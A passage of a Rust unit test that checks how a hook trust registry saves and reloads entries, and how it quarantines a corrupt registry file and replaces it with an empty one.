        registry.grant("/p/cognia.toml", "abc123");
        registry.save().await.unwrap();

        let loaded = TrustRegistry::load().await.unwrap();
        assert_eq!(loaded.entries.len(), 1);
        assert_eq!(loaded.entries[0].hooks_hash, "abc123");

        // Corrupt file is quarantined and replaced with an empty registry.
        tokio::fs::write(&path, b"{not json").await.unwrap();
        let recovered = TrustRegistry::load().await.unwrap();
        assert!(recovered.entries.is_empty());
        let quarantined = std::fs::read_dir(dir.path())
            .unwrap()
            .filter_map(|entry| entry.ok())
            .any(|entry| {
                entry
                    .file_name()
                    .to_string_lossy()
                    .starts_with("trusted_manifests.corrupt.")
            });
        assert!(quarantined);

        *TEST_TRUST_PATH_OVERRIDE.lock().unwrap() = None;
    }
}
